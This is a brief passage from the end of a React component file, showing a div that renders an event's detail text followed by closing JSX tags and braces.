                    <div className="text-[11px] opacity-90">{ev.detail}</div>
                  </div>
                );
              })
            )}
          </div>
        </div>
      </div>
    </div>
  );
}